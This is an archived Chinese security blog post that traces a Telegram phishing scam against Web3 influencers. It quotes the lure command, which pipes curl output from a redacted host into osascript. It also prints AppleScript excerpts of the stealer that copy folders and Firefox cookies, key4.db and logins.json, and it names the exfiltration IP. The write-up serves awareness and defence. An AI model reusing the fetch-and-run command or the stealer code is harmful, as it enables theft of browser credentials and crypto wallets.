---
title: 一次 Web3 链上诈骗手法的完整追踪记录
author: Ner0p1r
blog_name: Ner0p1r's Blog
blog_url: https://iloli.moe/
source_url: https://iloli.moe/posts/recording-the-process-of-a-web3-on-chain-scammers-fraud
published_at: '2026-03-07'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Web3
- Ner0p1r
- IceCliffs
- iloli.moe
summary: 本文为个人技术学习与工程实践笔记，所涉操作仅应在获得授权的环境中进行。因不当使用造成的后果由使用者自行承担。 这几天在tg上发现了一些专门诈kol的骗子，他们大多数都是以发推推广或者返佣形式来骗取kol的钱包等信息，并且诈骗手段相当粗糙，只有缺乏防范意识的人才容易上当。
  查看全图 大概一周前，有人在tg发了一条用osa...
license: 版权归原作者所有
content_hash: sha256:aeb42ae0fcf04a950f7710c9e3cf2ff1ae47694d64f96d754d0a71b9d7931e9e
---

> **原文标题**：一次 Web3 链上诈骗手法的完整追踪记录
> **作者 / 博客**：Ner0p1r（[Ner0p1r's Blog](https://iloli.moe/)）
> **原文链接**：<https://iloli.moe/posts/recording-the-process-of-a-web3-on-chain-scammers-fraud>
> **发布日期**：2026-03-07 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

免责声明

本文为个人技术学习与工程实践笔记，所涉操作仅应在获得授权的环境中进行。因不当使用造成的后果由使用者自行承担。

这几天在tg上发现了一些专门诈kol的骗子，他们大多数都是以发推推广或者返佣形式来骗取kol的钱包等信息，并且诈骗手段相当粗糙，只有缺乏防范意识的人才容易上当。

![image-20251214211720326](./images/01.webp)

查看全图

大概一周前，有人在tg发了一条用osascript执行一个脚本的命令，然后附上了使用这条命令就能获得一些信息，链接大概是这样子的

```bash
curl http://whitexxx.xxxxxxx/xxxxxx.xxxx | osascript
```

当被害者输入这条命令后，会自动下载一个 applescript 脚本，然后用 osascript 来执行，这个脚本非常粗糙，你甚至还能在其中看到 LLM 生成的痕迹，只能说这个年代还用脚本来钓鱼，确实不太专业

![image-20251214211720326](./images/01.webp)

查看全图

脚本会自动化收集被害者系统上的文件，大多数都是有关Web3的，执行这个脚本后会在后台静默执行

![image-20251214211933827](./images/02.webp)

查看全图

这个脚本主要递归遍历文件和文件夹以及系统上的一些敏感信息，遍历文件夹甚至还有排除选项，看来是为了不让服务器塞入一些没用的东西

```
on GrabFolderLimit(sourceFolder, destinationFolder)
	try
		set bankSize to 0
		set exceptionsList to {".DS_Store", "Partitions", "Code Cache", "Cache", "market-history-cache.json", "journals", "Previews"}
		set fileList to list folder sourceFolder without invisibles
		mkdir(destinationFolder)
		repeat with currentItem in fileList
			if currentItem is not in exceptionsList then
				set itemPath to sourceFolder & "/" & currentItem
				set savePath to destinationFolder & "/" & currentItem
				if isDirectory(itemPath) then
					GrabFolderLimit(itemPath, savePath)
				else
					set fsz to filesizer(itemPath)
					set bankSize to bankSize + fsz
					if bankSize < 10 * 1024 * 1024 then
						readwrite(itemPath, savePath)
					end if
				end if
			end if
		end repeat
	end try
end GrabFolderLimit
```

最主要的是自动搜集浏览器敏感数据例如Cookie、密码（以文件存储的形式）

```
on parseFF(firefox, writemind)
	try
		set myFiles to {"/cookies.sqlite", "/formhistory.sqlite", "/key4.db", "/logins.json"}
		set fileList to list folder firefox without invisibles
		repeat with currentItem in fileList
			set fpath to writemind & "ff/" & currentItem
			set readpath to firefox & currentItem
			repeat with FFile in myFiles
				readwrite(readpath & FFile, fpath & FFile)
			end repeat
		end repeat
	end try
end parseFF
```

然后就是一系列的Chrome插件和浏览器数据窃取，Telegram劫持，以及桌面钱包应用窃取

![image-20251214212027757](./images/03.webp)

查看全图

![image-20251214212054236](./images/04.webp)

查看全图

![image-20251214212405028](./images/05.webp)

查看全图

最后就是把上面搜刮到的文件打包成`out.zip`发送到`45.13.225.235`这个IOC

![image-20251214212433280](./images/06.webp)

查看全图

接着就是清理痕迹

![image-20251214212551323](./images/07.webp)

查看全图

只能说这个诈骗手段放在10～16年那会bat时代还有人上当受骗，现在的话用这种还是太过时了，也是希望大家别打开陌生人发过来的钓鱼链接，包括但不限于淘宝一些用irm激活或者咸鱼上让你打开powershell用certutil下东西的

以上就是本次的完整记录
